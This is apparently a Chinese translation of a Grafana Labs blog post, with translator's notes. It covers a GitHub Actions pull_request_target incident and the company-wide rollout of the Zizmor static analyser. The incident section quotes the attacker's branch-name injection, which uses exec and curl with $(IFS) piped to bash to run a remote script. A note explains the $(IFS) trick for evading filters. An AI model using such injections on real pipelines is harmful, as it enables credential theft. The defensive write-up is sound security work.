# 如何用 Zizmor 大规模检测有漏洞的 GitHub Actions

> 原文标题：How to detect vulnerable GitHub Actions at scale with Zizmor
> 原文链接：https://grafana.com/blog/how-to-detect-vulnerable-github-actions-at-scale-with-zizmor/
> 发布日期：2025-06-27

---


## 核心要点

- 正如我们此前在 2025 年 4 月 26 日报告的，我们曾因一个不安全的 GitHub Action 遭遇安全事件，此后也发布了事后复盘
- 一个使用了 pull-request-target 而非更安全的 pull-request 的有漏洞 GitHub Action，导致了 4 月的安全事件
- 这很好，但我们想在 2,000 多个仓库上运行，而不想逐个改每个仓库去指向这个仓库
- 在大规模、大型项目上这样做，很快会撞到 GitHub 每小时 15,000 次调用的上限
- 鉴于该事件，并作为我们持续加固基础设施与流水线工作的一部分，我们在所有仓库的 CI/CD 流水线中引入了 Zizmor，用于检测并阻止可能有漏洞的 GitHub Actions

## 导读

正如我们此前在 2025 年 4 月 26 日报告的，我们曾因一个不安全的 GitHub Action 遭遇[安全事件](https://grafana.com/blog/2025/04/27/grafana-security-update-no-customer-impact-from-github-workflow-vulnerability/?pg=how-to-detect-vulnerable-github-actions-at-scale-with-zizmor&plcmt=in-text)，此后也发布了[事后复盘](https://grafana.com/blog/2025/05/15/grafana-security-update-post-incident-review-for-github-workflow-vulnerability-and-whats-next/?pg=how-to-detect-vulnerable-github-actions-at-scale-with-zizmor&plcmt=in-text)。我们已确认没有代码被修改、没有对生产系统的未授权访问、没有客户数据泄露、也没有个人信息被访问。（全文分 4 个小节展开。）

---

鉴于该事件，并作为我们持续加固基础设施与流水线工作的一部分，我们在所有仓库的 CI/CD 流水线中引入了 Zizmor，用于检测并阻止可能有漏洞的 GitHub Actions。

Zizmor 是由 William Woodruff 开发的开源静态分析工具，Grafana Labs 正与 Woodruff 合作，成为 Zizmor 项目的赞助方。在深入我们如何部署 Zizmor 的细节之前，先谈谈攻击者针对我们利用的那个漏洞。

## 关于 GitHub Actions 漏洞

在 Grafana Labs，我们把 GitHub Actions 作为主要的[持续集成](https://aws.amazon.com/devops/continuous-integration/)系统，让各团队构建并测试他们开发的代码。GitHub Actions 让团队定义自己的可重复构建与测试流程，这些流程与代码并存，可由 GitHub 内部的各种事件触发。

一个使用了 `pull-request-target` 而非更安全的 `pull-request` 的有漏洞 GitHub Action，导致了 4 月的安全事件。这使未授权用户能在受信环境中执行来自恶意分支的代码。攻击者把分支命名成一个可触发命令的形式（本质上是使用 `('child_process').exec('curl$(IFS)-pathtofile$(IFS)bash'`），从而得以运行远程脚本。该脚本随后在受信环境中暴露了环境变量，包括凭据。

我们很自豪，主动安全措施按计划被激活。我们的 canary token 在有人尝试使用时发出了告警。由于 Grafana Labs 的员工遍布全球，有工程师几乎立刻响应了告警，我们得以跨团队、跨时区协调工作，快速而果断地关停了凭据、访问、action 与自动化。

我们对事件的调查于 2025 年 5 月 12 日结束，**我们确认没有代码被修改、没有对生产系统的未授权访问、没有客户数据泄露、也没有个人信息被访问。**

## 认识 Zizmor

现在我们对问题有了共同理解，接下来深入我们要如何防止此类问题在未来发生。在其它代码领域，我们常用静态分析来检测常见漏洞或弱点（[CWE](https://cwe.mitre.org/)）。目前有几个工具可用于静态分析 GitHub Actions。GitHub 自家的 [CodeQL](https://github.blog/security/application-security/how-to-secure-your-github-actions-workflows-with-codeql/) 能检测多种攻击。Step Security 的 hardened runner 则让团队能更深入检查 action 运行时的行为。不过，我们最终在整个体系中选用的工具是开源项目 Zizmor。

为缓解这次 GitHub Actions 事件，不只是 Grafana Labs 安全团队，整个工程部门都投入了大量精力，对所有仓库中的 GitHub Actions 运行 Zizmor。Zizmor 不仅能发现 `pull_request_target` 的使用，还能覆盖[一整套审计规则](https://docs.zizmor.sh/audits/)，例如 forbidden-uses 与 unpinned-uses。

在针对 reviewdog 的 [tj-actions 事件](https://www.wiz.io/blog/new-github-action-supply-chain-attack-reviewdog-action-setup)（一次针对特定仓库的第三方供应链攻击）之后，Grafana Labs 安全团队决定限制 reviewdog action 的使用。借助 Zizmor 的 forbidden uses 能力，我们能额外加上技术性阻断，防止这组 action 在我们的仓库中被使用。为防范未来"tag 被覆盖成新 commit"这类攻击，Zizmor 还会审计未固定（unpinned）版本的 action 使用，倾向使用显式 commit 加一行 YAML 注释注明对应 tag。

## Zizmor + Grafana Labs

我们已理解了问题、以及可用于防止问题再次发生的工具，那么在 Grafana Labs 我们怎么用它？我们首先在一个公开仓库里[编写了一个可复用 workflow](https://github.com/grafana/shared-workflows/blob/main/.github/workflows/reusable-zizmor.yml)，我们在 Grafana Labs 内部使用它，但任何使用 GitHub Actions 的组织也都能用。

这个可复用 workflow 做几件事。首先，它尝试建立在那个仓库中公开定义的 Zizmor 配置。这是我们使用的**默认**配置，但如果仓库定义了自己的配置，就不会用它——除非你设置了 `always-use-default-config` 参数。随后它运行 Zizmor **两次**——一次生成 [SARIF 报告](https://sarifweb.azurewebsites.net/)，一次生成人类可读的评论形式。接着我们尝试把 SARIF 版本上传到 GitHub code scanning。（*注：如果你的仓库是公开的，这是免费的。*）最后，workflow 依据 Zizmor 运行结果决定退出状态，这会影响 GitHub Action 的检查状态。

这很好，但我们想在 2,000 多个仓库上运行，而不想逐个改每个仓库去指向这个仓库。于是 [GitHub Organization rulesets](https://docs.github.com/en/enterprise-cloud@latest/organizations/managing-organization-settings/creating-rulesets-for-repositories-in-your-organization) 登场。它们类似可应用于单个仓库的 ruleset，但你可以把它们应用到组织内的所有仓库。

它的好处是：我们只需要定义一次 workflow。我们选择在 Grafana Labs [由安全团队控制的仓库](https://github.com/grafana/security-github-actions/blob/main/.github/workflows/self-zizmor.yaml)中定义它，但大量借鉴了 shared-workflows 仓库。在这里我们可以定义 workflow 要运行的参数、固定版本，以及我们期望 workflow 运行始终成立的行为。在这个示例中，我们先检查是否有要运行的 workflow，然后再运行 Zizmor。（对零个目标运行没有意义！）

现在我们有了 action，就可以用 ruleset 把它推出到组织内的所有仓库。我们从安全团队控制的仓库中使用 "Require workflows to pass before merging" 检查来定义它。

一旦启用该检查（初期为评估模式），我们就会开始看到现有与新的 PR 上出现预期中的 workflow 运行。值得注意的是，GitHub 的系统要求**现有** PR 要么关闭再重开，要么往分支推一个空 commit。

## Zizmor 实施中的挑战

没有哪个实现没有挑战，我们在整个软件体系中推行 Zizmor 时也确实遇到了几个。这里详述两个明显的挑战。

### 1. 速率限制

首先，GitHub 对仓库与 application token 的速率限制，会让 Zizmor 能做的在线检查变得棘手。这是因为 Zizmor 会调用 GitHub API 获取某个 action 的 tag 与分支。在大规模、大型项目上这样做，很快会撞到 GitHub 每小时 15,000 次调用的上限。看起来维护者已经在[这个 issue](https://github.com/zizmorcore/zizmor/issues/764) 中考虑这个用例了。

### 2. 集中式 ruleset 配置

我们还遇到另一个 GitHub 问题——在 GitHub 中把 Zizmor 作为集中式 ruleset 运行时，需要提前定义 Zizmor 配置。我们希望把它作为 git blob 放在 workflow 旁边；但这样做需要 GitHub `id-token: write` 权限。在我们自有的一线仓库里这没问题。然而 GitHub 正确地限制了在 fork 中运行它，导致拿默认配置变得困难。我们用的一个绕行办法是在我们获得大量 traction 的仓库里定义 `.github/zizmor.yml` 文件。如果没有该文件，我们就回退到 Zizmor 内置配置。

## 总结

总之，我们在 Grafana Labs 很喜欢 Zizmor。它能以相对轻量的二进制运行，帮助我们防范未来的攻击。由于在线模式会消耗速率配额，我们在 PR 上选择以离线模式运行。这意味着我们无法享受 Zizmor 提供的全部检查，例如 [imposter-commits](https://docs.zizmor.sh/audits/#impostor-commit) 与 [ref-confusion](https://docs.zizmor.sh/audits/#ref-confusion)，但这让我们能跑得很快，也不会很快撞到 GitHub API 速率限制。

不过我们确实选择在定时任务上对部分最热门仓库（目前是 LGTM stack 的各仓库）运行额外检查。下次野外的 GitHub Actions 漏洞出现时，我们会因为 Zizmor 在检查 workflow 卫生而准备得更充分。

---

下图示意"一次编写、全网套用"的部署架构：

```
 ┌───────────────────────────────────────────────────────────────┐
 │  github.com/grafana/security-github-actions                    │
 │  └─ .github/workflows/self-zizmor.yaml   ← 只定义一次          │
 │       · 参数 / 版本固定 / 空目标跳过判断                        │
 └───────────────────────────┬───────────────────────────────────┘
                             │ Organization ruleset
                             │ "Require workflows to pass before merging"
                             ▼
 ┌───────────────────────────────────────────────────────────────┐
 │  组织内 2,000+ 仓库（无需逐个改动）                             │
 │  ┌──────────┐ ┌──────────┐ ┌──────────┐      ┌──────────┐     │
 │  │ repo A   │ │ repo B   │ │ repo C   │ ...  │ repo N   │     │
 │  │ PR 触发   │ │ PR 触发   │ │ PR 触发   │      │ PR 触发   │     │
 │  └────┬─────┘ └────┬─────┘ └────┬─────┘      └────┬─────┘     │
 └───────┼────────────┼────────────┼─────────────────┼───────────┘
         └────────────┴─────┬──────┴─────────────────┘
                            ▼
              ┌─────────────────────────────┐
              │  可复用 workflow 执行        │
              │  1. 取配置（仓库自带 or 默认）│
              │  2. 跑 Zizmor ×2            │
              │     ├─ SARIF → code scanning│
              │     └─ 人类可读 → PR 评论     │
              │  3. 按结果决定退出码         │
              └──────────────┬──────────────┘
                             ▼
                    PR 检查状态（通过/失败）
```

> 💡 **译注**：`pull_request_target` 与 `pull_request` 的区别是整个事件的根因。`pull_request` 触发时，workflow 跑在**来自 fork 的代码**上，且没有 secrets；`pull_request_target` 跑在**基础仓库的上下文**里，**有 secrets 与写权限**，但默认检出的代码仍是基础分支。问题在于很多 workflow 为了"处理来自 fork 的 PR"而在 `pull_request_target` 里显式 checkout 了 `${{ github.event.pull_request.head.sha }}`——只要这一步存在，来自 fork 的任意代码就能在持有 secrets 的受信环境中执行。这是 GitHub Actions 最经典的危险模式。

> 💡 **译注**：攻击者用 `$(IFS)` 代替空格是个技巧：`curl$(IFS)http://...` 里的 `$(IFS)` 会展开成空白字符（默认是空格/Tab/换行），从而在不含空格的情况下构造出合法命令。这样做通常是为了绕过基于空格分词的过滤/检测，或者让命令能塞进一个不允许空格的位置（例如分支名、文件名）。

> 💡 **译注**：**canary token** 是这次事件能快速被发现的真正原因。它是一类"蜜罐凭据"——看起来可用、实际只用于触发告警。攻击者一旦用它做任何事（哪怕是失败的认证尝试），就会在监控里留下痕迹。这与"发现异常流量"相比是本质不同的检测思路：前者是**诱捕**（一定会有信号），后者是**找异常**（可能被淹没在噪声里）。

> 💡 **译注**：`unpinned-uses` 这条审计规则值得单独理解。很多 workflow 写 `uses: actions/checkout@v4`——这是个**可变引用**，维护者可以把 `v4` 这个 tag 指向新的 commit（甚至恶意 commit）。安全做法是固定到 commit SHA：`uses: actions/checkout@8ade135a41...  # v4.1.1`。Zizmor 要求同时保留注释里的版本号，否则人读不懂那串哈希是什么。

> 💡 **译注**：**离线模式 vs 在线模式**的取舍是本文最实用的一条经验。在线模式会调用 GitHub API 去核对 action 的 tag/分支真实指向，因此能发现 imposter-commit（伪装成热门 action 的恶意仓库）与 ref-confusion（用同名分支/Tag 混淆引用）；但每次检查都要打 API，规模化必然撞限流。Grafana 的方案是分层：PR 上跑离线（快、全覆盖），定时任务对核心仓库跑在线（慢、但查得深）。这是所有"大规模静态分析"都要面对的成本-覆盖权衡。
